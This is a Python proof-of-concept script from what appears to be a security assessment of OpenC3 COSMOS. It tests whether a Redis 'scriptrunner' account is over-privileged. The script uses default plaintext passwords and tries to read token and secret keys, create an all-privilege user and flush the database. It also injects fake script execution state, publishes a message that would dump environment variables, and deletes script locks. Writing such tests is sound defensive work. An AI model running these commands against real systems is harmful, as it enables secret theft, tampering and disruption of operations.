#!/usr/bin/env python3
"""
POC-16 (C-14): Redis ACL scriptrunner Account Over-Privilege Test
POC-16 (C-14): Redis ACL scriptrunner 帳號過度權限實測

Target: openc3-redis (port 6379) — scriptrunner user from users.acl

MITRE ATT&CK:
  T1078.003 (Valid Accounts: Local Accounts — over-privileged service account)
  T1548     (Abuse Elevation Control Mechanism)
  T1552.001 (Credentials in Files — scriptrunner password in .env)
SPARTA v3.1:
  IA-0007.02 (Compromise Ground System — privilege abuse)
  EX-0005    (Execution via scripting engine with excess Redis access)

Background
----------
From users.acl (actual file at cosmos-project/openc3-redis/users.acl):

  user scriptrunner on #<hash> \\
    resetkeys resetchannels \\
    ~running-script* ~*script-locks ~*script-breakpoints \\
    ~*openc3_log_messages \\
    &__anycable__ &_action_cable_internal &script-api:* \\
    -@all +@read +@write +@pubsub +@hash +@connection

The INTENDED scope is:
  Keys:     running-script*, *script-locks, *script-breakpoints,
            *openc3_log_messages
  Channels: __anycable__, _action_cable_internal, script-api:*

But several issues exist:

  Issue 1 — *openc3_log_messages* is a suffix-glob: the `*` at the
  START means it matches ANY key ending with "openc3_log_messages".
  Redis glob has no word-boundary concept. Could be used to read/write
  keys like "DEFAULT__openc3_log_messages" depending on key naming.

  Issue 2 — +@write on matched keys means the scriptrunner can modify
  running-script:* structures, including injecting script commands or
  clearing breakpoints used by security analysts.

  Issue 3 — +@pubsub with &script-api:* and &__anycable__ lets
  scriptrunner publish to ANY script-api: channel. A compromised
  scriptrunner can inject "run this malicious script" messages.

  Issue 4 — The scriptrunner password is plaintext in .env
  (OPENC3_SR_REDIS_PASSWORD=scriptrunnerpassword). Anyone reading .env
  or the compose env gets this account immediately.

  Issue 5 — scriptrunner lacks +@admin but has +@hash; HSET on
  running-script:* hashes (which store execution state, current line,
  variables) lets it manipulate live script execution context.

This PoC:
  Phase A — Connect as scriptrunner, verify ACL scope
  Phase B — Attempt boundary: try to read keys OUTSIDE scope
             (should fail — confirms ACL works in intended direction)
  Phase C — Demonstrate IN-scope over-privilege:
             HSET running-script:DEFAULT:poc16_test to inject data
             PUBLISH script-api:poc16 to inject channel message
             scan for *openc3_log_messages keys (Issue 1 test)
  Phase D — Enumerate all keys scriptrunner can actually reach vs
             intended design (gap analysis)

Usage
-----
  python3 poc_16_scriptrunner_acl_overreach.py \\
      --redis-host 127.0.0.1 \\
      --sr-user scriptrunner --sr-password scriptrunnerpassword \\
      --admin-user admin --admin-password adminpassword
"""

import argparse, json, time
from datetime import datetime
from pathlib import Path

try:
    import redis as redislib
except ImportError:
    import sys; print("[!] pip install redis", file=sys.stderr); sys.exit(1)


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


def try_connect(host, port, user, password):
    r = redislib.Redis(host=host, port=port, username=user,
                       password=password, decode_responses=True,
                       socket_timeout=5)
    # scriptrunner has +@connection but not +@admin, try RESET-safe probe
    try: r.ping()
    except Exception: pass
    return r


def try_cmd(r, *cmd):
    """Execute a Redis command; return (ok, result_or_error_str)."""
    try:
        result = r.execute_command(*cmd)
        return True, result
    except redislib.exceptions.NoPermissionError as e:
        return False, f"NOPERM: {e}"
    except redislib.exceptions.ResponseError as e:
        return False, f"ERR: {e}"
    except Exception as e:
        return False, f"EXC: {e}"


def phase_a(r_sr, evidence, ev) -> bool:
    log("=" * 60, ev)
    log("PHASE A — scriptrunner ACL verification", ev)
    log("=" * 60, ev)
    # scriptrunner has +@connection but NOT +@admin; ACL WHOAMI is @slow/@admin
    # verify by doing a key-pattern write it IS allowed to do
    ok, result = try_cmd(r_sr, "HSET", "running-script:DEFAULT:poc16_probe",
                         "probe", "1")
    if not ok:
        log(f"[!] cannot connect as scriptrunner (HSET probe failed): {result}", ev)
        return False
    log(f"[+] authenticated as scriptrunner (HSET running-script:* allowed)", ev)
    try_cmd(r_sr, "DEL", "running-script:DEFAULT:poc16_probe")

    # Read ACL info via admin if available (scriptrunner can't run ACL commands)
    evidence["acl_user"] = "scriptrunner"
    evidence["note"] = ("scriptrunner lacks +@admin; ACL WHOAMI/GETUSER not "
                        "permitted — verified auth via HSET on allowed key")
    return True


def phase_b_out_of_scope(r_sr, evidence, ev):
    """Try operations that SHOULD be blocked (confirms ACL is active)."""
    log("\n" + "=" * 60, ev)
    log("PHASE B — Out-of-scope access attempts (expect NOPERM)", ev)
    log("=" * 60, ev)
    out_of_scope = [
        ("GET", "OPENC3__TOKEN"),
        ("GET", "OPENC3__SUPER_SECRET"),
        ("SET", "OPENC3__TOKEN", "evil"),
        ("CONFIG", "GET", "maxmemory"),
        ("ACL", "LIST"),
        ("ACL", "SETUSER", "evil_user", "on", "nopass", "+@all"),
        ("KEYS", "*"),
        ("FLUSHDB",),
    ]
    results = []
    for cmd in out_of_scope:
        ok, result = try_cmd(r_sr, *cmd)
        sym = "  [ALLOWED! bug]" if ok else "  [BLOCKED OK]"
        log(f"{sym} {' '.join(str(c) for c in cmd)[:60]} -> {str(result)[:60]}", ev)
        results.append({"cmd": list(cmd), "allowed": ok, "result": str(result)[:100]})
    evidence["out_of_scope_attempts"] = results
    surprises = [r for r in results if r["allowed"]]
    if surprises:
        log(f"\n[!] {len(surprises)} out-of-scope commands SUCCEEDED — "
            f"ACL over-privilege confirmed!", ev)
    else:
        log("[*] All out-of-scope commands blocked — ACL boundary correct",
            ev)


def phase_c_in_scope_abuse(r_sr, evidence, ev):
    """Demonstrate harmful things possible WITHIN scriptrunner's allowed scope."""
    log("\n" + "=" * 60, ev)
    log("PHASE C — In-scope over-privilege abuse", ev)
    log("=" * 60, ev)

    # Issue 2: HSET on running-script:* (execution state injection)
    key = "running-script:DEFAULT:poc16_test"
    ok, r = try_cmd(r_sr, "HSET", key,
                    "name", "poc16_injected_script",
                    "state", "running",
                    "line_no", "9999",
                    "suite", "poc16_evil_suite")
    log(f"[+] HSET {key} (inject execution state): ok={ok} -> {r}", ev)
    if ok:
        ok2, val = try_cmd(r_sr, "HGETALL", key)
        log(f"    readback: {val}", ev)
    evidence["hset_running_script"] = {"ok": ok, "key": key}

    # Issue 3: PUBLISH to script-api: channel (inject script command)
    ok, r = try_cmd(r_sr, "PUBLISH", "script-api:poc16_channel",
                    '{"type":"start","script":"puts(ENV.to_h)"}')
    log(f"[+] PUBLISH script-api:poc16_channel (inject message): "
        f"ok={ok} -> {r} subscribers received", ev)
    evidence["publish_scriptapi"] = {"ok": ok, "subscribers": r}

    # Issue 1: scan for *openc3_log_messages (suffix glob)
    log("[*] Scanning for *openc3_log_messages keys (Issue 1 suffix glob)...",
        ev)
    matches = []
    try:
        for k in r_sr.scan_iter(match="*openc3_log_messages", count=200):
            matches.append(k)
            log(f"    found: {k}", ev)
    except Exception as ex:
        log(f"    scan error: {ex}", ev)
    log(f"[+] *openc3_log_messages matches: {len(matches)}", ev)
    evidence["log_msg_keys"] = matches

    # Issue 5: HSET on *script-locks to clear locks (disrupt analyst session)
    lock_key = "DEFAULT__script-locks"
    ok, r = try_cmd(r_sr, "DEL", lock_key)
    log(f"[+] DEL {lock_key} (clear script lock, disrupt analyst): "
        f"ok={ok}", ev)
    evidence["del_script_lock"] = {"ok": ok}

    # Cleanup poc16 test key
    r_sr.delete(key)


def phase_d_reachable_keys(r_sr, r_admin, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE D — Enumerate reachable keys vs intended design", ev)
    log("=" * 60, ev)
    patterns = ["running-script:*", "*script-locks",
                "*script-breakpoints", "*openc3_log_messages"]
    total_sr, total_all = 0, 0
    gap = {}
    for pat in patterns:
        sr_keys, all_keys = [], []
        try:
            for k in r_sr.scan_iter(match=pat, count=500):
                sr_keys.append(k)
        except Exception: pass
        if r_admin:
            try:
                for k in r_admin.scan_iter(match=pat, count=500):
                    all_keys.append(k)
            except Exception: pass
        log(f"  {pat:<35} scriptrunner can reach: {len(sr_keys):4}  "
            f"total in DB: {len(all_keys):4}", ev)
        gap[pat] = {"scriptrunner_reachable": len(sr_keys),
                    "total": len(all_keys)}
        total_sr += len(sr_keys)
        total_all += len(all_keys)
    log(f"\n[*] scriptrunner can reach {total_sr} keys "
        f"({total_all} total in matched patterns)", ev)
    evidence["key_gap_analysis"] = gap


def main():
    ap = argparse.ArgumentParser(
        description="POC-16 — scriptrunner ACL over-privilege (C-14)")
    ap.add_argument("--redis-host", default="localhost")
    ap.add_argument("--redis-port", type=int, default=6379)
    ap.add_argument("--sr-user", default="scriptrunner")
    ap.add_argument("--sr-password", default="scriptrunnerpassword")
    ap.add_argument("--admin-user", default="admin")
    ap.add_argument("--admin-password", default="adminpassword")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    out_dir = Path(args.output_dir); out_dir.mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-16", "finding_id": "C-14",
        "name": "scriptrunner ACL over-privilege",
        "mitre": ["T1078.003", "T1548", "T1552.001"],
        "sparta": ["IA-0007.02", "EX-0005"],
        "started": datetime.now().isoformat(),
    }

    log("POC-16 (C-14) — scriptrunner Redis ACL over-privilege", ev)
    r_sr = try_connect(args.redis_host, args.redis_port,
                       args.sr_user, args.sr_password)
    try:
        r_admin = try_connect(args.redis_host, args.redis_port,
                              args.admin_user, args.admin_password)
    except Exception:
        r_admin = None

    ok = phase_a(r_sr, evidence, ev)
    if ok:
        phase_b_out_of_scope(r_sr, evidence, ev)
        phase_c_in_scope_abuse(r_sr, evidence, ev)
        phase_d_reachable_keys(r_sr, r_admin, evidence, ev)
    evidence["success"] = ok

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = out_dir / f"poc_16_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")

if __name__ == "__main__":
    main()
